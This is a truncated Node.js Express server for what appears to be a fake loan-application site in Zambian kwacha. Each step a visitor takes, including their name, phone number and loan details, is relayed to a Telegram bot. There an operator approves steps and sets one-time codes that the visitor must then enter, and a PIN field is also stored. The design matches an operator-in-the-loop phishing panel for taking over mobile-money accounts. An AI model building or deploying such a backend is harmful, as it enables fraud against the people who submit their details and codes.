const express = require("express");
const path = require("path");
const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.static(__dirname));

let inquiries = [];
let nextId = 1;
let steps = {};

function isValidPhone(p) {
  const d = String(p).replace(/\D/g, "");
  return d.length >= 9 && d.length <= 15;
}

const escapeHTML = (value) =>
  String(value).replace(/[&<>"']/g, (char) =>
    ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[char])
  );

function formatCard(badge, title, rows, footerLines = []) {
  const lines = [
    `${badge} <b>${escapeHTML(title)}</b>`,
    "──────────────────────",
    ...rows.map(([label, val]) => `<b>${escapeHTML(label)}:</b> ${val}`),
  ];
  if (footerLines.length) {
    lines.push("──────────────────────", ...footerLines);
  }
  return lines.join("\n");
}

async function sendTelegram(text, replyMarkup) {
  const token = process.env.BOT_TOKEN;
  const chatId = process.env.CHAT_ID;
  if (!token || !chatId) {
    throw new Error("Telegram is not configured. Set BOT_TOKEN + CHAT_ID in Render.");
  }
  const body = { chat_id: chatId, text, parse_mode: "HTML" };
  if (replyMarkup) body.reply_markup = replyMarkup;
  const response = await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });
  const result = await response.json();
  if (!result.ok) throw new Error("Telegram could not send.");
  return result.result ? result.result.message_id : null;
}

function approveButtons(sessionId, step) {
  return {
    inline_keyboard: [
      [
        { text: "✅ Approve", callback_data: `step_approve:${sessionId}:${step}` },
        { text: "❌ Decline", callback_data: `step_decline:${sessionId}:${step}` },
      ],
    ],
  };
}

let telegramOffset = 0;

async function pollTelegram() {
  const token = process.env.BOT_TOKEN;
  if (!token) return;
  try {
    const res = await fetch(
      `https://api.telegram.org/bot${token}/getUpdates?timeout=5&offset=${telegramOffset}`
    );
    const data = await res.json();
    if (!data.result) return;

    for (const update of data.result) {
      telegramOffset = update.update_id + 1;

      // OTP: 
      if (update.message && update.message.text && update.message.text.startsWith("/otp")) {
        const parts = update.message.text.trim().split(/\s+/);
        const id = Number(parts[1]);
        const newOtp = parts[2];
        const item = inquiries.find((i) => i.id === id);

        if (item && /^[0-9]{4,6}$/.test(newOtp)) {
          item.otp = newOtp;
          item.status = "pending-otp";
          item.otpExpires = Date.now() + 119000; // 1:59

          await sendTelegram(
            formatCard(
              "🔐",
              "OTP Set (Expires 1:59)",
              [
                ["ID", `<code>#${item.id}</code>`],
                ["Client", escapeHTML(item.name)],
                ["Phone", `<code>${escapeHTML(item.phone)}</code>`],
                ["OTP", `<code>${newOtp}</code>`],
              ],
              ["Send this code to the client via SMS or WhatsApp."]
            )
          );
        } else {
          await sendTelegram(
            formatCard(
              "⚠️",
              "Invalid /otp Format",
              [["Usage", "<code>/otp ID OTP</code>"]],
              ["Example: <code>/otp </code>"]
            )
          );
        }
        continue;
      }

      if (!update.callback_query) continue;
      const cq = update.callback_query;
      const parts = String(cq.data).split(":");

      if (parts[0] === "step_approve" || parts[0] === "step_decline") {
        const sessionId = parts[1];
        const step = parts[2];
        const approved = parts[0] === "step_approve";
        const status = approved ? "approved" : "declined";
        steps[`${sessionId}_${step}`] = status;

        await fetch(`https://api.telegram.org/bot${token}/answerCallbackQuery`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ callback_query_id: cq.id, text: `Step ${status}` }),
        });

        await sendTelegram(
          formatCard(
            approved ? "✅" : "❌",
            `Step ${step.toUpperCase()} — ${status.toUpperCase()}`,
            [["Session", `<code>${escapeHTML(sessionId)}</code>`]]
          )
        );
      }
    }
  } catch (e) {
    console.log("Poll error", e.message);
  }
}

setInterval(pollTelegram, 2000);

app.get("/", (req, res) => res.sendFile(path.join(__dirname, "index.html")));

app.get("/api/step-status", (req, res) => {
  res.json({ status: steps[`${req.query.sessionId}_${req.query.step}`] || "pending" });
});

app.post("/api/step", async (req, res) => {
  try {
    const { sessionId, step, language, amount, duration, type, name } = req.body;
    let text = "";

    if (step === "language") {
      text = formatCard("🌐", "Step 1 · Language", [["Selection", escapeHTML(language)]]);
    }
    if (step === "loan") {
      text = formatCard("💰", "Step 2 · Loan Details", [
        ["Amount", `ZMW ${escapeHTML(amount)}`],
        ["Duration", `${escapeHTML(duration)} months`],
        ["Type", escapeHTML(type)],
      ]);
    }
    if (step === "name") {
      text = formatCard("👤", "Step 3 · Client Name", [["Name", escapeHTML(name)]]);
    }
    if (!text) return res.status(400).json({ message: "Unknown step" });

    await sendTelegram(text);
    res.json({ message: "Info sent" });
  } catch (e) {
    res.status(500).json({ message: e.message });
  }
});

app.post("/api/inquiry", async (req, res) => {
  try {
    const { sessionId, name, phone, amount, message, consent } = req.body;
    if (!name || !phone || !amount || !message || consent !== "yes") {
      return res.status(400).json({ message: "Please complete all fields." });
    }
    if (!isValidPhone(phone)) {
      return res.status(400).json({ message: "Enter valid phone" });
    }

    const item = {
      id: nextId++,
      name,
      phone,
      amount,
      message,
      consent,
      status: "pending-otp",
      otp: null,
      pin: null,
      otpExpires: null,
    };
    inquiries.push(item);
    steps[`${sessionId}_phone`] = "pending";

    await sendTelegram(
      formatCard(
        "📞",
        "Step 4 · Phone Approval",
        [
          ["ID", `<code>#${item.id}</code>`],
          ["Name", escapeHTML(name)],
          ["Phone", `<code>${escapeHTML(phone)}</code>`],
          ["Amount", `ZMW ${escapeHTML(amount)}`],
          ["Note", escapeHTML(message)],
        ],
        [
          "After approving, set OTP with:",
          `<code>/otp ${item.id} </code>`,
          ".",
        ]
      ),
      approveButtons(sessionId, "phone")
    );

    res.json({ message: "Waiting for Admin", id: item.id });
  } catch (e) {
    res.status(500).json({ message: e.message });
  }
});

app.post("/api/verify-otp", async (req, res) => {
  try {
    const { sessionId, id, otp } = req.body;
    const item = inquiries.find((i) => i.id === Number(id));
    if (!item) return res.status(404).json({ message: "Not found" });
    if (!item.otp) {
      return res.status(400).json({ message: ". Wait for SMS ." });
    }
    if (item.otpExpires && Date.now() > item.otpExpires) {
      return res.status(400).json({ message: "OTP expired after 1:59. Ask Admin for new OTP." });
    }
    if (String(item.otp) !== String(otp)) {
      return res.status(400).json({ message: ". OTP." });
    }

    item.status = "otp-verified";
    item.otp = null;
    item.otpExpires = null;
    steps[`${sessionId}_otp`] = "pending";

    await sendTelegram(
      formatCard(
        "🔑",
        "Step 5 · OTP Verified",
        [
          ["ID", `<code>#${item.id}</code>`],
          ["Name",
